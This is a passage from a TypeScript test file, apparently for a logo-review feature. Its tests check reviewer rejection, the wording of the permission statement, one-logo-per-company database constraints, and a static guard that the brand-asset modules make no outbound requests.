      "SELECT COUNT(*) AS n FROM audit_events WHERE action='business.brand_asset_approved'"),0);

    // Declining to publish needs no permission at all, so a refusal still works.
    const refused=await fixture.review.decide("reviewer",
      {...pinned,decision:"reject",notes:NOTES},NOW+1);
    assert.equal(refused.status,"rejected_asset");

    // The wording the product does stand behind is the one it shows, and it
    // claims nothing on the company's behalf: no ownership, no licence, no
    // grant of rights to Origin Trophy.
    assert.deepEqual([...APPROVABLE_PERMISSION_VERSIONS],[BRAND_ASSET_PERMISSION_VERSION]);
    for(const word of ["licen","terms","warrant","owns","grant"])
      assert.equal(BRAND_ASSET_PERMISSION_STATEMENT.toLowerCase().includes(word),false,
        `the confirmation must not read as a ${word}... clause`);
  } finally {fixture.sql.close();}
});

// 15
test("the database refuses a second pending or a second approved logo per company",async()=>{
  const fixture=setup();
  try {
    const asset=await submitLogo(fixture);
    const duplicate=(id:string,state:string)=>fixture.sql.prepare(
      `INSERT INTO brand_assets(id,company_id,kind,storage_key,mime_type,byte_size,checksum,
        width,height,state,permission_version,submitted_by,submitted_at,revision,
        approved_by,approved_at,reviewed_by,reviewed_at)
       VALUES (?,'acme','logo',?,'image/png',100,?,64,64,?,?,'owner',1,1,
         ?,?,?,?)`)
      .run(id,`brand/logo/acme/${id}`,"a".repeat(64),state,BRAND_ASSET_PERMISSION_VERSION,
        state==="approved"?"reviewer":null,state==="approved"?1:null,
        state==="approved"?"reviewer":null,state==="approved"?1:null);

    assert.throws(()=>duplicate("second-pending","pending"),/UNIQUE|constraint/i);
    duplicate("approved-one","approved");
    assert.throws(()=>duplicate("second-approved","approved"),/UNIQUE|constraint/i);
    assert.equal(count(fixture.sql,"SELECT COUNT(*) AS n FROM brand_assets"),2);
    assert.equal(asset.state,"pending");
  } finally {fixture.sql.close();}
});

// 16
test("no brand-asset path fetches anything, so there is no image it can be pointed at",()=>{
  // The upload is bytes, not a URL, and nothing in these modules can be given a
  // location to retrieve: there is no request-forgery surface to review because
  // there is no outbound request.
  for(const file of ["lib/business/brand-assets.ts","lib/business/brand-image.ts",
    "lib/business/brand-storage.ts","lib/business/brand-endpoints.ts"]) {
    const source=readFileSync(file,"utf8");
    assert.equal(/\bfetch\s*\(/.test(source),false,`${file} must not make outbound requests`);
    assert.equal(/\bnew URL\s*\(/.test(source),false,`${file} must not resolve caller-supplied locations`);
  }
});
